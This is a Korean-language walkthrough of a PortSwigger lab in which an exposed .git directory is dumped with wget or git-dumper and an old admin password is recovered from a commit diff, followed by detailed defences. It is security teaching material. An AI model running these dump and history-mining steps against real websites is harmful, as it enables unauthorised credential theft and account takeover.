# Lab: Information disclosure in version control history

## 개요

- **난이도**: Apprentice
- **주제**: Information Disclosure — `.git` 디렉터리 노출 / 버전 관리 이력 / 커밋 diff 에 남은 자격증명
- **링크**: https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-in-version-control-history

## 목표

노출된 `.git` 버전 관리 데이터를 통째로 받아 **이력(history)** 을 조사해
`administrator` 계정의 비밀번호를 얻고, 로그인 후 `carlos` 를 삭제한다.

## 배경 개념 — Git 저장소 구조와 이력 노출

```
[웹 루트에 .git 이 노출되면]
  /.git/ 아래에는 저장소 전체 메타데이터와 "과거 모든 버전" 이 들어 있다.
  → 현재 파일뿐 아니라 삭제된 파일·이전 커밋·diff 까지 복원 가능.

[.git 주요 구성]
  .git/HEAD          현재 브랜치 포인터 (ref: refs/heads/main)
  .git/config        저장소 설정(원격 URL 등)
  .git/index         스테이징 정보
  .git/objects/      모든 커밋·트리·blob (내용 주소 기반 저장)
  .git/refs/         브랜치/태그 포인터
  .git/logs/         reflog (HEAD 이동 이력)

[핵심]
  "비밀번호를 코드에서 제거한 커밋" 조차 이력에는 남는다.
  git 은 삭제를 "과거로 되돌릴 수 있는 변경" 으로 기록하기 때문이다.
  → 민감정보를 커밋한 뒤 지우는 것만으로는 안전하지 않다(히스토리 재작성 필요).
```

## 취약 지점

```
[근본 원인]
  1) 웹 서버가 /.git/ 디렉터리를 외부에 그대로 서빙
  2) 저장소 이력에 admin.conf 의 hard-coded 비밀번호가 커밋되어 있음
  3) 이후 "Remove admin password from config" 커밋이 값을 환경변수로 바꿨지만,
     diff 에 이전 값(비밀번호)이 그대로 남아 있음
```

## 공격 단계

### 1단계 — .git 노출 확인

브라우저로 `/.git/` 에 접근해 디렉터리/파일이 노출되는지 확인한다.

```
GET /.git/HEAD HTTP/1.1
Host: <lab-host>
```

```
ref: refs/heads/main
```

```
[해석]
  .git 메타데이터가 그대로 응답된다 → 저장소 전체를 복원할 수 있다.
```

### 2단계 — 저장소 전체 다운로드

`.git` 디렉터리를 재귀적으로 내려받아 로컬 저장소로 복원한다.

```bash
# 방법 1: wget 으로 재귀 다운로드
wget -r https://<lab-host>/.git/

# 방법 2: git-dumper (권장)
pip install git-dumper
git-dumper https://<lab-host>/.git/ ./leaked-repo
```

```
[원리]
  git-dumper 는 .git/objects, refs, HEAD 등을 수집해
  실제 커밋 트리로 재구성해 준다.
```

### 3단계 — 이력(history) 조사

복원한 저장소에서 커밋 로그를 확인한다.

```bash
cd leaked-repo
git log --oneline --all
```

```
... Remove admin password from config
... Add admin config
...
```

```
[의미]
  "Remove admin password from config" 커밋이 눈에 띈다.
  → 비밀번호를 제거했다는 것은, 그 이전 커밋에 비밀번호가 있었다는 뜻.
```

### 4단계 — diff 에서 비밀번호 확인

해당 커밋의 변경 내용(diff)을 확인한다.

```bash
git show <commit-hash>
```

```diff
- password = "<ADMIN_PASSWORD>"
+ password = os.environ["ADMIN_PASSWORD"]
```

```
[발견]
  환경변수로 바꾸기 전의 hard-coded 관리자 비밀번호가 diff 에 그대로 보인다.
```

### 5단계 — 관리자 로그인 및 carlos 삭제

얻은 비밀번호로 `administrator` 계정에 로그인하고 관리자 인터페이스에서 `carlos` 를 삭제한다.

```
[정리]
  /.git 노출 확인 → 저장소 전체 덤프
    → git log 로 "Remove admin password" 커밋 발견
    → git show diff 에서 이전 비밀번호 확인
    → administrator 로그인 → carlos 삭제
```

## 정보 노출 탐색 포인트 정리

```
[버전 관리 노출 경로]
  - /.git/            (Git)
  - /.svn/            (Subversion)
  - /.hg/             (Mercurial)
  - /.bzr/            (Bazaar)
  - /CVS/ , /Web-INF/ 등

[확인 신호]
  - /.git/HEAD → "ref: refs/heads/main"
  - /.git/config 에 원격 URL·사용자 정보
  - 디렉터리 리스팅이 열려 있으면 objects 목록까지 노출

[도구]
  - git-dumper, GitHacker : .git 복원 자동화
  - wget -r, Burp Content Discovery
  - git log / git show / git reflog / git diff 로 이력 추적
  - trufflehog, gitleaks : 저장소 내 시크릿 탐지

[확인 절차]
  1) .git/.svn 등 노출 여부 확인
  2) 저장소 덤프·복원
  3) 전체 커밋 이력과 diff 에서 자격증명·키 검색
  4) 삭제된 파일/과거 커밋까지 확인
```

## 방어

```
[근본 원칙]
  버전 관리 메타데이터와 배포 산출물을 웹 루트에 두지 않는다.
  민감정보는 커밋 자체를 하지 않는다.

[구체적 방어]
  1. 웹 루트에서 .git/.svn 등 차단
     - 웹 서버 설정으로 /.git, /.svn, /.hg 경로 deny.
     - 배포 시 저장소 디렉터리를 제외하고 빌드 산출물만 배포.

  2. 시크릿을 커밋하지 않는다
     - 비밀번호·키는 환경변수/시크릿 매니저로 관리.
     - .gitignore, pre-commit hook(gitleaks/trufflehog)로 유출 방지.

  3. 유출 시 이력 재작성 + 로테이션
     - 이미 커밋된 시크릿은 git filter-repo/BFG 로 이력에서 제거.
     - 노출된 자격증명은 즉시 교체(로테이션)한다.
     - "커밋에서 지웠다" 는 것만으로 안전하다고 착각하지 않는다.

  4. 배포/설정 점검
     - 디렉터리 리스팅 비활성화.
     - Source map, .env, 백업 파일 등 개발 산출물 노출 점검.
```

## 핵심 정리

- `/.git/` 이 외부에 노출되어 저장소 전체를 덤프·복원할 수 있었다.
- `git log` 에서 `"Remove admin password from config"` 커밋을 발견하고, `git show` diff 에서 이전의 hard-coded 관리자 비밀번호를 확인했다.
- **비밀번호를 코드에서 제거해도 Git 이력에는 남는다**는 점이 핵심이다.
- 방어는 `.git` 등 버전관리 경로 차단 + 시크릿 커밋 금지 + 유출 시 이력 재작성·자격증명 로테이션이다.

## 배운 점

- `.git` 노출은 단순 파일 유출이 아니라 **과거 커밋·삭제된 파일까지 전부 복원**되는 심각한 정보 노출이다.
- 삭제/수정 커밋의 diff 에 이전 민감정보가 그대로 남을 수 있다.
- `git-dumper`/`wget -r` 로 저장소를 복원하고 `git log`/`git show` 로 이력을 추적하면 자격증명을 찾을 수 있다.
- 시크릿은 커밋하지 말아야 하며, 유출 시 이력 재작성과 자격증명 교체가 함께 필요하다.
